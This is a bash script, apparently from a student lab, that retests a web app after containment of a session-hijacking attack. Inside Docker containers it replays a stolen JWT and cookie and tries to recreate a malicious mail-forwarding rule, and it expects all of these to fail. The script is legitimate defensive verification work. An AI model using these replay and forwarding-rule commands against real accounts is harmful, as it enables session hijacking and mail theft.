#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — EV16 RETEST A'
echo 'Run: EVID-20261202 | after containment, no reset'
echo
S '[ATTACKER 172.26.0.3]'
C 'curl login; replay old JWT; old cookie /profile; recreate rule'
docker exec -i web-attk-identity-session-hijacking.attacker.student bash -s <<'INNER'
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'login .3: HTTP %{http_code}\n' -X POST "$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=N3w_Us3r01!2026'
JWT=$(cat /tmp/live_victim.jwt)
curl -s -o /dev/null -w 'old JWT /api/me: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
curl -s -o /dev/null -w 'old cookie /profile: HTTP %{http_code}\n' -b /tmp/live.jar "$BASE/profile"
curl -s -o /dev/null -w 'recreate rule: HTTP %{http_code}\n' -b /tmp/live.jar -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker2@datn.local'
INNER
echo
S '[VICTIM 172.26.0.4]'
C 'login with new password; send mail'
docker exec -i web-attk-identity-session-hijacking.victim.student bash -s <<'INNER'
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'victim login: HTTP %{http_code}\n' -c /tmp/victim_retest.jar -X POST "$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=N3w_Us3r01!2026'
curl -s -o /dev/null -w 'victim send: HTTP %{http_code}\n' -b /tmp/victim_retest.jar -X POST "$BASE/mail/send" --data-urlencode 'to=user01@datn.local' --data-urlencode 'subject=EV16 retest' --data-urlencode 'body=no forward expected'
INNER
echo
S '[DATABASE]'
C 'silite3 forwarding_rules; mails'
docker exec web-attk-identity-session-hijacking.victim-portal.student sqlite3 /home/ubuntu/webapp/datn.db "SELECT user_id,target_address FROM forwarding_rules; SELECT owner,subject,forwarded FROM mails WHERE subject='EV16 retest';"
echo
echo 'Expected: attacker 403; victim 303/200; no attacker rule; forwarded=0'
